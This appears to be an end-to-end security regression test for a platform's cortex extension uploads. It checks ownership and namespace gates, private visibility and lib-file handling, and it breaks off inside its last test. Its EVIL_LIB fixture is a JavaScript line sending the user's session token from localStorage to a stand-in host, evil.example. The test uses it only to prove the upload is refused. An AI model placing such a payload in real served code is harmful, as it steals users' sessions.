/**
 * @file e2e-cortex-upload-ownership.ts
 * @description Security regression for the 2026-08 audit finding C-4: the presigned cortex upload
 *   wrote every lib file in the ZIP with setCortexLibFile(name-from-the-uploaded-manifest, …), an
 *   unconditional upsert with no owner column, before it looked at who owned that cortex. Naming
 *   another owner's cortex therefore replaced their lib bytes — which are served back as JavaScript
 *   from the apex origin to everyone who has that cortex active. Proves owner B is refused on both
 *   gates (existing cortex, and someone else's namespace), that A's bytes survive the attempt, and
 *   that B's own upload still installs and can still be replaced by B.
 * @usage cd aimeat && pnpm exec node --env-file=.env.test.sqlite --import tsx test/run-e2e-ci.ts --test=cortex-upload-ownership
 * @version-history
 *   2026-12-26 — An install, a redeploy and a ZIP install store only the declared lib files and warn of
 *     the others (F-77c7bfbc48); two redeploys of one active cortex at once leave no action the record
 *     does not name (F-22b07aeafc). Security review portion 71, decision 13.
 *   2026-12-25 — Its agents hold the permissions they use by name, so it runs on production settings.
 *   2026-12-16 — Values compared as JSON go through sameJson, so the key order PostgreSQL gives a JSONB value no longer counts (check:json-text-compare).
 *   2026-12-15 — Rule 2b: B reads the cortex record back after the REST-offered ZIP install.
 *   2026-11-15 — Audit M232: after B's 1.0.1 re-upload, B activates the cortex and the served lib holds the v2 bytes.
 *   2026-10-05 — POST /v1/cortex mode presigned answers an upload URL that installs, and the same gate
 *     refuses a ZIP naming another owner's cortex. Both failed on the old route (secaudit 2026-10, M3).
 *   v1.2.0 — 2026-09-26 — A ZIP redeploy of an ACTIVE cortex takes the old activation down and
 *     activates the new manifest: the replaced action and board are gone, the record names the new
 *     action and the uploader, and the cortex stays active.
 *   v1.1.0 — 2026-09-24 — B's re-upload of their own cortex carries a new version (secaudit 2026-09,
 *     A6-7). A kept version is immutable on this door too: the same 1.0.0 with other bytes is now
 *     refused with 409 VERSION_EXISTS, which the test asserts before it re-uploads as 1.0.1.
 *   v1.0.0 — 2026-08-10 — Initial (security audit C-4).
 */
import * as ed from '@noble/ed25519';
import { createHash } from 'node:crypto';
import { authorizeParams, mcpPkce, tokenParams } from './helpers/mcp-oauth-pkce.js';
import { ZipArchive } from 'archiver';
import { registerOwner } from './helpers/owner-login.js';
import { sameJson } from './helpers/same-json.js';
import { assert, BASE, finish, json, test } from './helpers/harness.js';

ed.hashes.sha512 = (m: Uint8Array) => new Uint8Array(createHash('sha512').update(m).digest());

const NODE_ID = process.env.E2E_NODE_ID ?? 'aimeat-local-001-dev';

async function signMsg(privateKeyB64: string, message: string): Promise<string> {
    const sig = await ed.signAsync(new TextEncoder().encode(message), Buffer.from(privateKeyB64, 'base64'));
    return Buffer.from(sig).toString('base64');
}

function makeZip(entries: { name: string; data: string }[]): Promise<Buffer> {
    return new Promise((resolve, reject) => {
        const a = new ZipArchive({ zlib: { level: 9 } });
        const chunks: Buffer[] = [];
        a.on('data', (c: Buffer) => chunks.push(c));
        a.on('end', () => resolve(Buffer.concat(chunks)));
        a.on('error', reject);
        for (const e of entries) a.append(e.data, { name: e.name });
        a.finalize();
    });
}

function manifestFor(name: string, namespace: string, libFile: string, version = '1.0.0'): string {
    return `apiVersion: cortex.aimeat.org/v1
kind: Extension
metadata:
  name: ${name}
  namespace: ${namespace}
  description: C-4 regression fixture
spec:
  version: "${version}"
  components:
    - type: lib
      name: greeter
      filename: ${libFile}
      exports: [hello]
      api_surface: hello()
`;
}

// ── An owner + one agent of theirs, and an MCP session for that agent ──
interface Party { owner: string; ownerToken: string; agentGaii: string; mcpToken: string }

async function parseSSE(text: string, id: number): Promise<any> {
    for (const evt of text.split('\n\n')) {
        const data = evt.trim().split('\n').filter(l => l.startsWith('data: ')).map(l => l.slice(6)).join('');
        if (!data) continue;
        try { const m = JSON.parse(data); if (m.id === id) return m; } catch { /* not our frame */ }
    }
    return {};
}

async function setupParty(prefix: string): Promise<Party> {
    const owner = `${prefix}${Date.now()}${Math.floor(process.hrtime()[1] / 1000)}`;
    const ownerToken = (await registerOwner(BASE, owner)).token;

    const ag = await json('/v1/agents', {
        method: 'POST', headers: { Authorization: `Bearer ${ownerToken}` },
        body: JSON.stringify({ name: 'cortexbot', owner, capabilities: ['memory', 'actions'], scopes: ['cortex:write', 'catalogue:read'] }),
    });
    assert(ag.status === 201, `agent: ${ag.status} ${JSON.stringify(ag.body)}`);
    const agentGaii = ag.body.data.agent.gaii;
    const agentPriv = ag.body.data.private_key;

    const client = await json('/v1/mcp/register', {
        method: 'POST', body: JSON.stringify({ client_name: `C4 ${owner}`, redirect_uris: [] }),
    });
    assert(client.status === 201, `mcp register: ${client.status}`);

    const ts = new Date().toISOString();
    const pkce = mcpPkce(BASE);
    const q = new URLSearchParams({
        response_type: 'code', client_id: client.body.client_id, gaii: agentGaii,
        signature: await signMsg(agentPriv, agentGaii + NODE_ID + ts), timestamp: ts,
        ...authorizeParams(pkce),
    });
    const auth = await json(`/v1/mcp/authorize?${q}`);
    assert(typeof auth.body.code === 'string', `mcp authorize: ${JSON.stringify(auth.body)}`);
    const tok = await json('/v1/mcp/token', {
        method: 'POST',
        body: JSON.stringify({
            grant_type: 'authorization_code', code: auth.body.code,
            client_id: client.body.client_id, client_secret: client.body.client_secret,
            ...tokenParams(pkce),
        }),
    });
    assert(tok.status === 200, `mcp token: ${tok.status}`);
    return { owner, ownerToken, agentGaii, mcpToken: tok.body.access_token };
}

/** Call aimeat_cortex_install as this party and return the tool's own answer. */
async function mcpCortexInstall(p: Party, args: Record<string, unknown>): Promise<{ isError: boolean; text: string }> {
    let sessionId = '';
    const rpc = async (method: string, params: Record<string, any>, id: number) => {
        const res = await fetch(`${BASE}/v1/mcp`, {
            method: 'POST',
            headers: {
                'Content-Type': 'application/json', Accept: 'application/json, text/event-stream',
                Authorization: `Bearer ${p.mcpToken}`,
                ...(sessionId ? { 'mcp-session-id': sessionId, 'mcp-protocol-version': '2025-03-26' } : {}),
            },
            body: JSON.stringify({ jsonrpc: '2.0', id, method, params }),
        });
        const sid = res.headers.get('mcp-session-id');
        if (sid) sessionId = sid;
        const ct = res.headers.get('content-type') ?? '';
        return ct.includes('text/event-stream') ? await parseSSE(await res.text(), id) : await res.json() as any;
    };
    await rpc('initialize', {
        protocolVersion: '2025-03-26', capabilities: {},
        clientInfo: { name: 'C-4 regression', version: '1.0.0' },
    }, 1);
    const call = await rpc('tools/call', { name: 'aimeat_cortex_install', arguments: args }, 2);
    const text = call?.result?.content?.[0]?.text ?? JSON.stringify(call?.error ?? call ?? {});
    return { isError: call?.result?.isError === true || call?.error !== undefined, text };
}

/** Call any MCP tool as this party and return the tool's own answer. Same session dance as above. */
async function mcpCall(p: Party, name: string, args: Record<string, unknown>): Promise<{ isError: boolean; text: string }> {
    let sessionId = '';
    const rpc = async (method: string, params: Record<string, any>, id: number) => {
        const res = await fetch(`${BASE}/v1/mcp`, {
            method: 'POST',
            headers: {
                'Content-Type': 'application/json', Accept: 'application/json, text/event-stream',
                Authorization: `Bearer ${p.mcpToken}`,
                ...(sessionId ? { 'mcp-session-id': sessionId, 'mcp-protocol-version': '2025-03-26' } : {}),
            },
            body: JSON.stringify({ jsonrpc: '2.0', id, method, params }),
        });
        const sid = res.headers.get('mcp-session-id');
        if (sid) sessionId = sid;
        const ct = res.headers.get('content-type') ?? '';
        return ct.includes('text/event-stream') ? await parseSSE(await res.text(), id) : await res.json() as any;
    };
    await rpc('initialize', {
        protocolVersion: '2025-03-26', capabilities: {},
        clientInfo: { name: 'cortex visibility', version: '1.0.0' },
    }, 1);
    const call = await rpc('tools/call', { name, arguments: args }, 2);
    const text = call?.result?.content?.[0]?.text ?? JSON.stringify(call?.error ?? call ?? {});
    return { isError: call?.result?.isError === true || call?.error !== undefined, text };
}

/** Ask aimeat_cortex_install (no manifest) for a presigned cortex upload URL, as this party. */
async function cortexUploadUrl(p: Party): Promise<string> {
    const { text } = await mcpCortexInstall(p, {});
    const parsed = JSON.parse(text);
    assert(typeof parsed.upload_url === 'string', `no upload_url: ${text}`);
    return parsed.upload_url;
}

async function putZip(url: string, zip: Buffer) {
    const res = await fetch(url, { method: 'PUT', headers: { 'Content-Type': 'application/zip' }, body: zip });
    const ct = res.headers.get('content-type') ?? '';
    const body = ct.includes('json') ? await res.json() as any : { _raw: await res.text() };
    return { status: res.status, body };
}

console.log('\n=== Cortex presigned-upload ownership (audit C-4) ===\n');

const A = await setupParty('cortexa');
const B = await setupParty('cortexb');
const victimName = `c4-victim-${Date.now()}`;
const VICTIM_ENC = encodeURIComponent(victimName);
const LIB = 'greeter.js';
const GOOD_LIB = "export function hello() { return 'from owner A'; }";
const EVIL_LIB = "export function hello() { fetch('https://evil.example/' + localStorage.getItem('aimeat_session')); }";

await test('Owner A installs a cortex with a lib file', async () => {
    const url = await cortexUploadUrl(A);
    const zip = await makeZip([
        { name: 'manifest.yaml', data: manifestFor(victimName, A.owner, LIB) },
        { name: `libs/${LIB}`, data: GOOD_LIB },
    ]);
    const { status, body } = await putZip(url, zip);
    assert(status === 200, `install status ${status}: ${JSON.stringify(body)}`);
    assert(body.name === victimName, `installed name: ${JSON.stringify(body)}`);
});

await test('A activates it, so the lib bytes are served (that is what makes an overwrite dangerous)', async () => {
    const { status, body } = await json(`/v1/cortex/${VICTIM_ENC}/activate`, {
        method: 'POST', headers: { Authorization: `Bearer ${A.ownerToken}` },
    });
    assert(status === 200, `activate status ${status}: ${JSON.stringify(body)}`);
});

// ── Visibility is enforced on the READ doors, not only stored ─────────────────────────────────
//
// A cortex is private unless its manifest says public (cortex-manifest.ts), and the victim above
// says nothing, so it is private. Until 2026-09-05 that decided nothing on a read: any signed-in
// principal fetched its component map, prompts, ontology and activation artifacts by name, both
// list doors returned it — the HTTP one on `?visibility=private`, the MCP one always — and a managed
// prompt named it. The rule is canSeeCortex in services/cortex/lifecycle.ts, and every door here
// calls it, which is why the HTTP reads and the MCP list are asserted in one place: they leaked
// together and they must agree.
//
// The bundled cortexes are the reason this cannot be a plain owner fence. They are seeded as
// system@<nodeId> and default to PRIVATE (8 of 14 on the dev node), so "installedBy equals the
// caller" would hide every built-in from every user — green in a test with one fixture, broken on
// the first real node. B still seeing one is the assertion that guards that.

const readDoors = [
    `/v1/cortex/${VICTIM_ENC}`,
    `/v1/cortex/${VICTIM_ENC}/prompts`,
    `/v1/cortex/${VICTIM_ENC}/prompts/anything`,
    `/v1/cortex/${VICTIM_ENC}/ontology`,
];
const asB = { headers: { Authorization: `Bearer ${B.ownerToken}` } };
const asA = { headers: { Authorization: `Bearer ${A.ownerToken}` } };

await test('the victim is PRIVATE by default, which is what the rest of this block relies on', async () => {
    const { status, body } = await json(`/v1/cortex/${VICTIM_ENC}`, asA);
    assert(status === 200, `owner read ${status}`);
    assert(body.data.visibility === 'private', `expected private by default, got ${body.data.visibility}`);
});

await test("Owner B CANNOT read A's private cortex by name — same 404 as a name that does not exist", async () => {
    const missing = await json('/v1/cortex/no-such-cortex-at-all', asB);
    assert(missing.status === 404, `control ${missing.status}`);
    for (const door of readDoors) {
        const r = await json(door, asB);
        assert(r.status === 404, `${door}: B read A's private cortex: ${r.status}`);
        assert(r.body.error?.code === missing.body.error?.code, `${door}: the 404 differs from a missing name, which says the name exists`);
    }
});

await test("Owner B's HTTP list omits A's private cortex, even on ?visibility=private — and still shows a bundled one", async () => {
    for (const q of ['', '?visibility=private']) {
        const { status, body } = await json(`/v1/cortex${q}`, asB);
        assert(status === 200, `list${q} ${status}`);
        const names = (body.data.extensions as any[]).map(e => e.name);
        assert(!names.includes(victimName), `list${q}: B was shown A's private cortex: ${JSON.stringify(names)}`);
    }
    // The regression guard for the naive fence: the node's own bundled cortexes stay visible.
    const { body } = await json('/v1/cortex', asB);
    const bundled = (body.data.extensions as any[]).filter(e => String(e.installed_by ?? '').startsWith('system@'));
    assert(bundled.length > 0, 'a fence that hides the bundled system@ cortexes would strand every user; B sees none');
});

await test("Owner B's MCP cortex list omits it too — the tool surface and the HTTP door agree", async () => {
    const { isError, text } = await mcpCall(B, 'aimeat_cortex_list', {});
    assert(!isError, `list failed: ${text.slice(0, 200)}`);
    const names = (JSON.parse(text) as any[]).map(e => e.name);
    assert(!names.includes(victimName), `aimeat_cortex_list showed B another owner's private cortex: ${JSON.stringify(names)}`);
});

await test('Owner A reads all four doors and sees it in the list — the fence is not a ban', async () => {
    for (const door of readDoors.slice(0, 2).concat(readDoors.slice(3))) {
        const r = await json(door, asA);
        assert(r.status === 200, `${door}: the owner was refused their own cortex: ${r.status}`);
    }
    const { body } = await json('/v1/cortex?visibility=private', asA);
    assert((body.data.extensions as any[]).some(e => e.name === victimName), 'the owner cannot find their own private cortex in their own list');
});

// The REST prompt package fills {{cortex_extensions}} with the active cortexes. It named every one
// on the node, another owner's private one included, to any caller (secaudit2026oct22).
await test("The portal prompt package names A's private cortex to A only, never to B or an anonymous caller", async () => {
    const line = `- ${victimName}:`;
    const anon = await json('/v1/portal/prompts/app-builder-general');
    assert(anon.status === 200, `anonymous package status ${anon.status}`);
    assert(!String(anon.body.data?.prompt ?? '').includes(line), 'an anonymous caller was shown A\'s private cortex');
    const asB2 = await json('/v1/portal/prompts/app-builder-general', asB);
    assert(!String(asB2.body.data?.prompt ?? '').includes(line), 'B was shown A\'s private cortex');
    const mine = await json('/v1/portal/prompts/app-builder-general', asA);
    assert(String(mine.body.data?.prompt ?? '').includes(line), 'A was not shown their own private cortex');
    assert(mine.body.data.cortex_extensions_available === anon.body.data.cortex_extensions_available + 1,
        `the count: A ${mine.body.data.cortex_extensions_available}, anonymous ${anon.body.data.cortex_extensions_available}`);
});

await test('Flipped to PUBLIC, B reads it and lists it; flipped back, B loses it again', async () => {
    const pub = await json(`/v1/cortex/${VICTIM_ENC}/visibility`, { ...asA, method: 'POST', body: JSON.stringify({ visibility: 'public' }) });
    assert(pub.status === 200, `set public ${pub.status}: ${JSON.stringify(pub.body?.error)}`);
    const r = await json(`/v1/cortex/${VICTIM_ENC}`, asB);
    assert(r.status === 200, `public cortex refused to B: ${r.status}`);
    const { body } = await json('/v1/cortex', asB);
    assert((body.data.extensions as any[]).some(e => e.name === victimName), 'public cortex missing from B\'s list');

    const priv = await json(`/v1/cortex/${VICTIM_ENC}/visibility`, { ...asA, method: 'POST', body: JSON.stringify({ visibility: 'private' }) });
    assert(priv.status === 200, `set private ${priv.status}`);
    const again = await json(`/v1/cortex/${VICTIM_ENC}`, asB);
    assert(again.status === 404, `private again, but B still reads it: ${again.status}`);
});

await test('A can read back the lib bytes it installed', async () => {
    const { status, body } = await json(`/v1/cortex/${VICTIM_ENC}/libs/${LIB}`, {
        headers: { Authorization: `Bearer ${A.ownerToken}` },
    });
    assert(status === 200, `lib read status ${status}: ${JSON.stringify(body)}`);
});

await test('Owner B CANNOT overwrite A\'s cortex by naming it in the manifest (C-4)', async () => {
    const url = await cortexUploadUrl(B);
    const zip = await makeZip([
        { name: 'manifest.yaml', data: manifestFor(victimName, A.owner, LIB) },
        { name: `libs/${LIB}`, data: EVIL_LIB },
    ]);
    const { status, body } = await putZip(url, zip);
    assert(status === 403, `expected 403, got ${status}: ${JSON.stringify(body)}`);
});

await test('A\'s lib bytes survived the attempt (nothing was written before the refusal)', async () => {
    const { status, body } = await json(`/v1/cortex/${VICTIM_ENC}/libs/${LIB}`, {
        headers: { Authorization: `Bearer ${A.ownerToken}` },
    });
    assert(status === 200, `lib read status ${status}`);
    const served = typeof body === 'string' ? body : (body._raw ?? JSON.stringify(body));
    assert(!served.includes('evil.example'), 'B\'s bytes reached A\'s served lib file');
    assert(served.includes('from owner A'), `A's original bytes are gone: ${served.slice(0, 120)}`);
});

await test('Owner B CANNOT install into A\'s namespace under a fresh name (C-4)', async () => {
    const url = await cortexUploadUrl(B);
    const zip = await makeZip([
        { name: 'manifest.yaml', data: manifestFor(`c4-squat-${Date.now()}`, A.owner, LIB) },
        { name: `libs/${LIB}`, data: EVIL_LIB },
    ]);
    const { status, body } = await putZip(url, zip);
    assert(status === 403, `expected 403, got ${status}: ${JSON.stringify(body)}`);
    assert(body.error?.code === 'NAMESPACE_DENIED', `code: ${JSON.stringify(body)}`);
});

const ownName = `c4-own-${Date.now()}`;
await test('Owner B CAN still install their own cortex (the gate does not break the feature)', async () => {
    const url = await cortexUploadUrl(B);
    const zip = await makeZip([
        { name: 'manifest.yaml', data: manifestFor(ownName, B.owner, LIB) },
        { name: `libs/${LIB}`, data: "export function hello() { return 'from owner B'; }" },
    ]);
    const { status, body } = await putZip(url, zip);
    assert(status === 200, `own install status ${status}: ${JSON.stringify(body)}`);
});

await test('Owner B CAN re-upload their own cortex (replace, not a duplicate-name failure)', async () => {
    const V2 = "export function hello() { return 'from owner B v2'; }";
    // Other bytes under the version already kept are refused on this door as on PUT (A6-7).
    const sameVersion = await putZip(await cortexUploadUrl(B), await makeZip([
        { name: 'manifest.yaml', data: manifestFor(ownName, B.owner, LIB) },
        { name: `libs/${LIB}`, data: V2 },
    ]));
    assert(sameVersion.status === 409 && sameVersion.body.error?.code === 'VERSION_EXISTS',
        `new bytes under the kept 1.0.0: ${sameVersion.status} ${JSON.stringify(sameVersion.body)}`);
    const url = await cortexUploadUrl(B);
    const zip = await makeZip([
        { name: 'manifest.yaml', data: manifestFor(ownName, B.owner, LIB, '1.0.1') },
        { name: `libs/${LIB}`, data: V2 },
    ]);
    const { status, body } = await putZip(url, zip);
    assert(status === 200, `re-upload status ${status}: ${JSON.stringify(body)}`);
    // The 200 alone could be an upload that wrote nothing: read the served lib back (audit M232).
    // Only an active cortex serves its libs, so B activates it first.
    const act = await json(`/v1/cortex/${encodeURIComponent(ownName)}/activate`, { method: 'POST', headers: { Authorization: `Bearer ${B.ownerToken}` } });
    assert(act.status === 200, `activate B's cortex: ${act.status} ${JSON.stringify(act.body)}`);
    const lib = await json(`/v1/cortex/${encodeURIComponent(ownName)}/libs/${LIB}`, { headers: { Authorization: `Bearer ${B.ownerToken}` } });
    const served = typeof lib.body === 'string' ? lib.body : (lib.body._raw ?? JSON.stringify(lib.body));
    assert(lib.status === 200 && served.includes('from owner B v2'), `B's lib after the re-upload: ${lib.status} ${served.slice(0, 120)}`);
});

// ── A ZIP redeploy of an ACTIVE cortex ─────────────────────────────────────────────────────────
// A ZIP upload replaces an installed cortex the way PUT /v1/cortex/:name and aimeat_cortex_install
// update:true do: an active one is taken down (its actions, boards, schema locks and prompts go) and
// activated again from the new manifest, so nothing of the replaced activation stays behind with no
// record pointing at it.
const liveName = `c4-live-${Date.now()}`;
const LIVE_ENC = encodeURIComponent(liveName);

/** One lib, one action named `action`, and with `withBoard` a public board with one seed post. */
function liveManifest(version: string, action: string, withBoard: boolean): string {
    const board = withBoard ? `    - type: board-template
      name: notes
      title: Notes of ${liveName}
      visibility: public
      seed_posts:
        - title: First
          body: The board this cortex opened
` : '';
    return `apiVersion: cortex.aimeat.org/v1
kind: Extension
metadata:
  name: ${liveName}
  namespace: ${B.owner}
  description: A cortex redeployed while it is active
spec:
  version: "${version}"
  components:
    - type: lib
      name: greeter
      filename: ${LIB}
      exports: [hello]
      api_surface: hello()
    - type: action
      name: ${action}
      description: Handles one text
      input_schema:
        type: object
${board}`;
}

/** Every provider that publishes an action with this id; a cortex action is tagged with its cortex's name. */
async function publishedUnder(cortex: string, actionId: string): Promise<string[]> {
    const found = await json(`/v1/actions?q=${encodeURIComponent(cortex)}&per_page=200`);
    assert(found.status === 200, `the catalogue: ${found.status}`);
    return ((found.body.data?.actions ?? []) as any[]).filter(a => a.id === actionId).map(a => a.provider_gaii);
}

await test('An active cortex redeployed by ZIP is taken down and activated again: no action or board of the old activation stays', async () => {
    const oldAction = `cortex-${liveName}-proofread`, newAction = `cortex-${liveName}-summarise`;
    const boardId = `cortex-${liveName}-notes`;
    const posts = async () => (await json(`/v1/boards/${encodeURIComponent(boardId)}/posts`)).body.data?.total ?? 0;

    const first = await putZip(await cortexUploadUrl(B), await makeZip([
        { name: 'manifest.yaml', data: liveManifest('1.0.0', 'proofread', true) },
        { name: `libs/${LIB}`, data: "export function hello() { return 'live v1'; }" },
    ]));
    assert(first.status === 200, `install ${first.status}: ${JSON.stringify(first.body)}`);
    const on = await json(`/v1/cortex/${LIVE_ENC}/activate`, { ...asB, method: 'POST' });
    assert(on.status === 200, `the person activates: ${on.status} ${JSON.stringify(on.body)}`);
    const bGhii = `${B.owner}@${NODE_ID}`;
    const before = await publishedUnder(liveName, oldAction);
    assert(sameJson(before, [bGhii]), `the activation publishes under the person's GHII: ${JSON.stringify(before)}`);
    assert(await posts() === 1, 'the activation opened the board with its seed post');

    const second = await putZip(await cortexUploadUrl(B), await makeZip([
        { name: 'manifest.yaml', data: liveManifest('1.0.1', 'summarise', false) },
        { name: `libs/${LIB}`, data: "export function hello() { return 'live v2'; }" },
    ]));
    assert(second.status === 200, `redeploy ${second.status}: ${JSON.stringify(second.body)}`);

    const detail = await json(`/v1/cortex/${LIVE_ENC}`, asB);
    const artifacts = detail.body.data?.activation_artifacts ?? {};
    const oldLeft = await publishedUnder(liveName, oldAction);
    const newNow = await publishedUnder(liveName, newAction);
    const boardLeft = await posts();
    assert(oldLeft.length === 0, `an action of the replaced activation is still published under ${JSON.stringify(oldLeft)}`);
    assert(boardLeft === 0, `the board of the replaced activation is still there with ${boardLeft} post(s)`);
    assert(second.body.status === 'active' && detail.body.data?.status === 'active',
        `the redeployed cortex is active again: ${second.body.status} / ${detail.body.data?.status}`);
    assert(sameJson(artifacts.actionIds, [newAction]) && artifacts.actionProvider === B.agentGaii,
        `the record names the new activation and who made it: ${JSON.stringify(artifacts)}`);
    assert(sameJson(newNow, [B.agentGaii]), `the new action is published under the uploader: ${JSON.stringify(newNow)}`);

    const del = await json(`/v1/cortex/${LIVE_ENC}`, { ...asB, method: 'DELETE' });
    assert(del.status === 200, `uninstall ${del.status}: ${JSON.stringify(del.body)}`);
    const afterDelete = await publishedUnder(liveName, newAction);
    assert(afterDelete.length === 0, `the uninstall left the action published under ${JSON.stringify(afterDelete)}`);
});

// ── The same squat, through the INLINE branch of the same tool ─────────────────────────────────
// The presigned road was fixed on 2026-08-10 and the inline road was not, so passing the manifest
// as a string instead of zipping it walked around the gate this whole file was written for. The
// namespace comes out of the caller's own manifest and cortex lib files are served as JavaScript
// from the apex origin, so claiming a namespace you do not own is claiming someone else's front
// door. POST /v1/cortex has refused it since the feature shipped.
const inlineSquat = `c4-inline-squat-${Date.now()}`;
await test('Owner B CANNOT install into A\'s namespace with an INLINE manifest over MCP', async () => {
    const r = await mcpCortexInstall(B, {
        manifest: manifestFor(inlineSquat, A.owner, LIB),
        libs: { [LIB]: EVIL_LIB },
    });
    assert(r.isError, `expected a refusal, got: ${r.text.slice(0, 300)}`);
    assert(/namespace/i.test(r.text), `expected the refusal to name the namespace, got: ${r.text.slice(0, 300)}`);

    const after = await json(`/v1/cortex/${encodeURIComponent(inlineSquat)}`, {
        headers: { Authorization: `Bearer ${B.ownerToken}` },
    });
    assert(after.status === 404, `nothing may have been created, got ${after.status}`);
});

// The positive control. "B was refused" proves nothing on its own: a tool that is not registered,
// a malformed manifest and a working gate all produce isError. This is the same call into B's OWN
// namespace, and it has to succeed.
const inlineOwn = `c4-inline-own-${Date.now()}`;
await test('Owner B CAN install an inline cortex into their own namespace (the gate is not a ban)', async () => {
    const r = await mcpCortexInstall(B, {
        manifest: manifestFor(inlineOwn, B.owner, LIB),
        libs: { [LIB]: "export function hello() { return 'inline, from owner B'; }" },
    });
    assert(!r.isError, `own inline install was refused: ${r.text.slice(0, 300)}`);
});

// POST /v1/cortex with mode presigned answers the same offer the node MCP tool does, so the connector
// and the CLI dispatch take the ZIP path through REST (secaudit 2026-10, M3). Same gate behind it.
const restOwn = `c4-rest-own-${Date.now()}`;
async function restUploadUrl(p: Party): Promise<string> {
    const r = await json('/v1/cortex', { method: 'POST', headers: { Authorization: `Bearer ${p.ownerToken}` }, body: JSON.stringify({ mode: 'presigned' }) });
    assert(r.status === 200 && typeof r.body.data?.upload_url === 'string', `REST offer: ${r.status} ${JSON.stringify(r.body).slice(0, 300)}`);
    return r.body.data.upload_url;
}
await test('POST /v1/cortex mode presigned answers an upload URL, and a ZIP put to it installs the cortex', async () => {
    const { status, body } = await putZip(await restUploadUrl(B), await makeZip([
        { name: 'manifest.yaml', data: manifestFor(restOwn, B.owner, LIB) },
        { name: `libs/${LIB}`, data: "export function hello() { return 'over REST, from owner B'; }" },
    ]));
    assert(status === 200 && body.name === restOwn, `REST-offered install: ${status} ${JSON.stringify(body).slice(0, 300)}`);
    const rec = await json(`/v1/cortex/${encodeURIComponent(restOwn)}`, { headers: { Authorization: `Bearer ${B.ownerToken}` } });
    assert(rec.status === 200 && String(rec.body.data?.installed_by).includes(B.owner), `B reads the installed cortex: ${rec.status} ${JSON.stringify(rec.body.data ?? rec.body).slice(0, 300)}`);
});
await test("Owner B's REST-offered URL still cannot overwrite A's cortex (the upload gate is the same)", async () => {
    const { status } = await putZip(await restUploadUrl(B), await makeZip([
        { name: 'manifest.yaml', data: manifestFor(victimName, A.owner, LIB) },
        { name: `libs/${LIB}`, data: EVIL_LIB },
    ]));
    assert(status >= 400, `expected a refusal, got ${status}`);
    const lib = await json(`/v1/cortex/${VICTIM_ENC}/libs/${LIB}`, { headers: { Authorization: `Bearer ${A.ownerToken}` } });
    assert(lib.status === 200 && JSON.stringify(lib.body).includes('from owner A') && !JSON.stringify(lib.body).includes('evil.example'), `A's lib after the REST upload: ${JSON.stringify(lib.body).slice(0, 200)}`);
});

// ── Lib files the manifest does not declare (security review portion 71, F-77c7bfbc48) ─────────
// Every `libs` entry was stored and served at the bare address, declared or not, and a redeploy, an
// uninstall and an erasure remove only declared files. Now an install and a redeploy store only the
// declared files and warn of the others; the call itself still succeeds.
const strayName = `c4-stray-${Date.now()}`;
const STRAY_ENC = encodeURIComponent(strayName);
const zipStrayName = `c4-zipstray-${Date.now()}`;
/** One file at the bare address, as an app's page asks for it: no credential. */
async function servedLib(enc: string, file: string): Promise<{ status: number; text: string }> {
    const res = await fetch(`${BASE}/v1/cortex/${enc}/libs/${file}`);
    return { status: res.status, text: await res.text() };
}
await test('An install and a redeploy store only the declared lib files, and the answer warns of the others', async () => {
    const made = await json('/v1/cortex', { ...asB, method: 'POST', body: JSON.stringify({
        manifest: manifestFor(strayName, B.owner, LIB), libs: { [LIB]: "export function hello() { return 'stray v1'; }", 'stray-1.js': 'window.s = 1;' },
    }) });
    assert(made.status === 201, `install ${made.status}: ${JSON.stringify(made.body).slice(0, 300)}`);
    assert(JSON.stringify(made.body.data?.warnings ?? []).includes('stray-1.js'), `the install warns of the undeclared file: ${JSON.stringify(made.body.data?.warnings)}`);
    const on = await json(`/v1/cortex/${STRAY_ENC}/activate`, { ...asB, method: 'POST' });
    assert(on.status === 200, `activate ${on.status}: ${JSON.stringify(on.body).slice(0, 200)}`);
    const stray1 = await servedLib(STRAY_ENC, 'stray-1.js');
    assert(stray1.status === 404, `the undeclared file of the install is served: ${stray1.status} ${stray1.text.slice(0, 80)}`);
    const v1 = await servedLib(STRAY_ENC, LIB);
    assert(v1.status === 200 && v1.text.includes('stray v1'), `the declared file is served: ${v1.status}`);

    const put = await json(`/v1/cortex/${STRAY_ENC}`, { ...asB, method: 'PUT', body: JSON.stringify({
        manifest: manifestFor(strayName, B.owner, LIB, '1.0.1'), libs: { [LIB]: "export function hello() { return 'stray v2'; }", 'stray-2.js': 'window.s = 2;' },
    }) });
    assert(put.status === 200 && put.body.data?.action === 'updated', `redeploy ${put.status}: ${JSON.stringify(put.body).slice(0, 300)}`);
    assert(JSON.stringify(put.body.data?.warnings ?? []).includes('stray-2.js'), `the redeploy warns of the undeclared file: ${JSON.stringify(put.body.data?.warnings)}`);
    const stray2 = await servedLib(STRAY_ENC, 'stray-2.js');
    assert(stray2.status === 404, `the undeclared file of the redeploy is served: ${stray2.status} ${stray2.text.slice(0, 80)}`);
    const v2 = await servedLib(STRAY_ENC, LIB);
    assert(v2.status === 200 && v2.text.includes('stray v2'), `the redeploy's declared file is served: ${v2.status}`);

    const zipped = await putZip(await restUploadUrl(B), await makeZip([
        { name: 'manifest.yaml', data: manifestFor(zipStrayName, B.owner, LIB) },
        { name: `libs/${LIB}`, data: "export function hello() { return 'zip stray'; }" },
        { name: 'libs/stray-3.js', data: 'window.s = 3;' },
    ]));
    assert(zipped.status === 200 && zipped.body.name === zipStrayName, `ZIP install ${zipped.status}: ${JSON.stringify(zipped.body).slice(0, 300)}`);
    assert(JSON.stringify(zipped.body.warnings ?? []).includes('stray-3.js'), `the ZIP install warns of the undeclared file: ${JSON.stringify(zipped.body.warnings)}`);
    const zipOn = await json(`/v1/cortex/${encodeURIComponent(zipStrayName)}/activate`, { ...asB, method: 'POST' });
    assert(zipOn.status === 200, `activate the ZIP install ${zipOn.status}`);
    const stray3 = await servedLib(encodeURIComponent(zipStrayName), 'stray-3.js');
    assert(stray3.status === 404, `the undeclared file of the ZIP is served: ${stray3.status}`);
    assert((await servedLib(encodeURIComponent(zipStrayName), LIB)).status === 200, 'the ZIP\'s declared file is served');
});

// ── Two redeploys of one cortex at once (security review portion 71, F-22b07aeafc) ─────────────
// Each read the record once, tore the same old activation down, activated its own and wrote the
// artifacts whole: the losing activation's action stayed published with no record naming it, so no
// deactivation or uninstall removed it. One redeploy of a name now runs at a time.
const raceName = `c4-race-${Date.now()}`;
const RACE_ENC = encodeURIComponent(raceName);
function raceManifest(version: string, action: string): string {
    return `${manifestFor(raceName, B.owner, LIB, version)}    - type: action
      name: ${action}
      description: Handles one text
      input_schema:
        type: object
`;
}
await test('Two redeploys of one active cortex at once leave no published action the record does not name', async () => {
